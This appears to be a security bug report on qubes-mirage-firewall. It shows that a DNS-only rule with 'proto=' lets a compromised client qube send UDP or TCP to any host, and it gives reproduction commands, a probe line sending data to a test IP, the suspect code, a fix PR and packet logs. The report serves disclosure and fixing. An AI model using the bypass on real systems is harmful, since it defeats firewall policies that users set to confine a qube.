# A specialtarget=dns rule with proto=udp or proto=tcp lets a client qube send to any address and port [sec:mid]

1. A compromised client qube can send UDP to any address and port when its user limited it to DNS with `accept specialtarget=dns proto=udp` followed by `drop`. With `proto=tcp`, it can send TCP the same way. Either way it gets past the firewall policy set in dom0 with `qvm-firewall`. I tested this on bare-metal Qubes OS 4.3.2. On current main (`80bdb884`), the firewall forwarded UDP to 198.51.100.7:9999 and 198.51.100.7:53, past the drop rule. It also forwarded TCP SYNs to 198.51.100.7:80. DNS itself still works. The default rules have no DNS rule with `proto=`, so only users who add such a rule are affected.

   ```
   # dom0
   qvm-firewall <client> reset
   qvm-firewall <client> del --rule-no 0
   qvm-firewall <client> add accept specialtarget=dns proto=udp
   qvm-firewall <client> add drop
   # net qube
   sudo tcpdump -nn -i <vif of the mirage firewall> udp port 9999
   # client qube
   echo test > /dev/udp/198.51.100.7/9999
   ```

   Expected: only DNS to the Qubes DNS addresses on port 53 leaves the firewall.
   Actual: the packet to 198.51.100.7:9999 leaves the firewall.

   I think the cause is in `matches_proto`. A rule with `proto=` takes the `Some rule_proto, _` branch, which checks only the protocol and ports and never looks at `specialtarget`: https://github.com/mirage/qubes-mirage-firewall/blob/80bdb88499771ed74fbeae001f24b58643a2acbb/rules.ml#L36-L41

   Until there is a fix, use `accept specialtarget=dns` without `proto=`. It already means UDP and TCP port 53 to the Qubes DNS addresses only.

   #243 fixes this point. I tested it on the same machine and posted the result there. With #243, only DNS to the Qubes DNS addresses on port 53 leaves the firewall, for both `proto=udp` and `proto=tcp`. Normal rules behave as they do on main.

2. Traffic from one client qube to another client qube behind the same Mirage firewall is checked only against the sending qube's rules. With the default `accept` rule, it is forwarded. The Linux sys-firewall behaves differently. The Qubes docs say "Normally any networking traffic between qubes is prohibited for security reasons" (https://doc.qubes-os.org/en/latest/user/security-in-qubes/firewall.html#enabling-networking-between-two-qubes). In #243, palainp wrote that this traffic should probably be denied unless the user adds a rule for it. He also wrote that it needs a separate PR, because it changes behaviour for users. #243 doesn't cover this point, and I didn't test it.

Proof page with the results table and all raw logs: https://github.com/faycalbaklouti/qubes-os-security-lab/blob/538c83c044c5158cf0adcac72f94a49eb42a9aa5/proofs/mirage__qubes-mirage-firewall__243-244/243.md

<details><summary>Decisive lines (net qube capture on the firewall's vif, client probe results)</summary>

main `80bdb884`, rules `accept proto=udp specialtarget=dns`, `drop`:
```
vif411.0 UDP 10.137.0.7:21252 > 198.51.100.7:9999 payload=b'A-ext-9999'
vif411.0 UDP 10.137.0.7:12203 > 198.51.100.7:53 payload=b'A-ext-53'
udp:198.51.100.7:9999:A-ext-9999         -> reply b'echo:A-ext-9999'
```
#243 `9a2b99ed`, same rules:
```
dnsudp:10.139.1.1:example.com            -> reply 198.51.100.7
udp:198.51.100.7:9999:A-ext-9999         -> no reply (TimeoutError)
udp:198.51.100.7:53:A-ext-53             -> no reply (TimeoutError)
```
</details>

Written with AI assistance: AI models found the bug, ran the tests on Qubes OS 4.3.2 and wrote this text; no person re-ran the steps by hand.
